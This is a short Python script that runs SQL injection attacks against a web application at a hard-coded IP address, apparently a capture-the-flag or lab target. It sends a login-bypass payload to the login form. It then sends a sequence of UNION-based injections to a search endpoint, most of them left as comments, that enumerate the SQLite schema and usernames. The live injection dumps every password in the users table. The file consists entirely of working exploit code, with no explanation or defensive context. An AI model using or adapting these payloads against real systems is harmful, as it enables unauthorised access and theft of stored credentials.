import urllib.parse

import requests

session = requests.Session()


def get_seession_cookies():
    url = "http://62.173.140.174:36100/login"
    payload = {
        "username": "' OR substr((SELECT username FROM users WHERE id=1), 1, 5) LIKE 'admin%'--",
        "password": "x"
    }
    response = session.post(
        url,
        data=payload,
    )
    print(response.text)
    print(response.headers.get("Set-Cookie"))
    print(response.status_code)
    print(len(response.text))
    print(response.url)


def search():
    # code = '''user ' OR '1'='1' UNION SELECT null, null, null, null, null FROM users --'''
    # code = "user' UNION SELECT NULL, NULL, NULL, NULL --"
    # code = "user' UNION SELECT 'AAA', 'BBB', 'CCC', 'DDD', 'EEE' --"
    # code = "user' UNION SELECT NULL, 'AAA', group_concat(name, ', '), 'DDD', NULL FROM sqlite_master WHERE type='table' --"
    # code = "user' UNION SELECT NULL, 'AAA', group_concat(sql, ' | '), 'DDD', NULL FROM sqlite_master WHERE type='table' AND name='users' --"
    # code = "user' UNION SELECT NULL, 'AAA', substr(sql, 1, 200), 'DDD', NULL FROM sqlite_master WHERE type='table' AND name='users' --"
    # code = "user' UNION SELECT NULL, 'AAA', group_concat(username, ', '), 'DDD', NULL FROM users --"
    # code = "user' UNION SELECT NULL, 'AAA', password, 'RESULT', NULL FROM users WHERE id=1 --"
    code = "user' UNION SELECT NULL, group_concat(password, ', '), sqlite_version(), 'RESULT', NULL FROM users --"
    print(code)
    response = session.get(
        f"http://62.173.140.174:36100/search?q={urllib.parse.quote(code)}",
    )

    print(response.text)
    print(response.status_code)
    print(len(response.text))
    print(response.url)


if __name__ == '__main__':
    get_seession_cookies()
    search()
